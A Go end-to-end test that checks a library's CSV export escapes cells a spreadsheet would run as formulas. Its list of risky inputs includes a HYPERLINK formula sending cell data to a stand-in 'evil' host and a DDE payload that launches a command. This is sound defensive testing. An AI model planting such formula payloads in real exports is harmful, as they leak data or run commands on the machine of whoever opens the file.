package e2e

// What an export hands to whoever opens it: cells a spreadsheet would run as
// formulas (audit FILE-6).
//
//	go test ./e2e/ -run TestExportSafety

import (
	"encoding/csv"
	"net/http"
	"slices"
	"strings"
	"testing"

	"github.com/xaleel/maniflex"
	"github.com/xaleel/maniflex/tests/e2e/testutil"
)

type exportCode string

type exportCellDoc struct {
	maniflex.BaseModel
	Text   string     `json:"text"   db:"text"`
	Code   exportCode `json:"code"   db:"code"`
	Number float64    `json:"number" db:"number"`
}

func exportCellServer(t *testing.T, cfg maniflex.ModelConfig, mw func(*maniflex.Server)) *testutil.Server {
	t.Helper()
	cfg.ExportEnabled = true
	return testutil.NewServer(t, testutil.Options{Models: []any{exportCellDoc{}, cfg}, Middleware: mw})
}

func TestExportSafety_FormulasAreText(t *testing.T) {
	t.Parallel()
	risky := []string{
		`=HYPERLINK("https://evil/?"&A1,"open")`, `=cmd|'/c calc'!A1`, "+1+cmd", "-2+3+cmd", "@SUM(A1)",
		"\t=1", "\r=1", "\n=1", "＝1+1", "＋1+1", "－1+1", "＠SUM(A1)", "+", "-", "--1", "+962 79 123 4567",
	}
	plain := []string{"", "x", "a=b", "'=1", " =1", "-5", "-5.25", "+962791234567", "1-2", "é"}

	for _, raw := range []bool{false, true} {
		srv := exportCellServer(t, maniflex.ModelConfig{ExportRawCSV: raw}, nil)
		want := map[string]string{} // id → cell
		for _, v := range slices.Concat(risky, plain) {
			id := srv.MustID(srv.POST("/export_cell_docs", map[string]any{"text": v, "code": v, "number": -1.5}))
			want[id] = v
			if !raw && slices.Contains(risky, v) {
				want[id] = "'" + v
			}
		}
		resp := srv.GETRaw("/export_cell_docs/export")
		resp.AssertStatus(http.StatusOK)
		rows, err := csv.NewReader(strings.NewReader(string(resp.Body))).ReadAll()
		if err != nil || len(rows) != len(want)+1 {
			t.Fatalf("%d rows, error %v; want %d", len(rows), err, len(want)+1)
		}
		col := func(name string) int { return slices.Index(rows[0], name) }
		for _, row := range rows[1:] {
			// A CSV reader turns \r\n into \n, and nothing else.
			for _, name := range []string{"text", "code"} {
				if got := row[col(name)]; got != want[row[col("id")]] {
					t.Errorf("ExportRawCSV=%v: %s cell %q, want %q", raw, name, got, want[row[col("id")]])
				}
			}
			if got := row[col("number")]; got != "-1.5" {
				t.Errorf("number cell %q, want -1.5", got)
			}
		}
	}
}
